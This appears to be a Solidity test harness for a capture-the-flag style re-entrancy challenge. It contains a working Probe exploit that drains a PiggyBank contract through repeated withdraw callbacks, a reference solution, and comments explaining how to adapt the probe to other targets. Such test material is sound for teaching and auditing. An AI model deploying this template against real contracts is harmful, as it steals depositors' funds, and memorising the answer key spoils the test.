// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {PiggyBank} from "../src/PiggyBank.sol";

interface Vm {
    function deal(address who, uint256 amount) external;
    function startPrank(address who) external;
    function stopPrank() external;
}

// RECIPE FL-R-001: re-entrancy harness.
//
// Proves whether a function updates its own state before or after it hands
// control to the caller. Reuse the Probe contract; change the four marked lines.

/// The reusable part. A contract that calls back into the target while the
/// target is still in the middle of paying it.
contract Probe {
    PiggyBank public immutable target;
    address public immutable owner;
    uint256 public depth;
    uint256 internal constant MAX_DEPTH = 10; // CHANGE (4): stay clear of gas and call-depth limits

    constructor(PiggyBank target_) {
        target = target_;
        owner = msg.sender;
    }

    function run() external payable {
        target.deposit{value: msg.value}(); // CHANGE (1): how the probe gets a position in the target
        target.withdraw(); //                 CHANGE (2): the function that calls out before it updates state
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "sweep failed");
    }

    // CHANGE (3): for a token callback, move this body into tokensReceived,
    // onERC721Received or onERC1155Received.
    receive() external payable {
        // Stop while one more withdrawal still fits. If the last inner call fails, everything reverts.
        if (depth < MAX_DEPTH && address(target).balance >= msg.value) {
            depth++;
            target.withdraw();
        }
    }
}

abstract contract ReentrancyScenario {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address internal constant PLAYER = address(0xA11CE);
    uint256 internal constant POOL = 10 ether;
    uint256 internal constant STAKE = 1 ether;
    PiggyBank internal bank;

    // 1. Scenario: the bank holds other people's deposits; the player has one ether.
    function setUp() public {
        bank = new PiggyBank();
        vm.deal(address(this), POOL);
        bank.deposit{value: POOL}();
        vm.deal(PLAYER, STAKE);
    }

    // 2. Win condition: final state only. It does not know how the attempt works.
    function _isSolved() internal view returns (bool) {
        return address(bank).balance == 0 && PLAYER.balance == POOL + STAKE;
    }

    // 3. The attempt: the only part a solver writes.
    function _attempt() internal virtual;

    function test_solved() public {
        require(!_isSolved(), "scenario must start unsolved");
        vm.startPrank(PLAYER);
        _attempt();
        vm.stopPrank();
        require(_isSolved(), "win condition not met");
    }
}

contract ReferenceSolution is ReentrancyScenario {
    function _attempt() internal override {
        Probe probe = new Probe(bank);
        probe.run{value: STAKE}();
    }
}
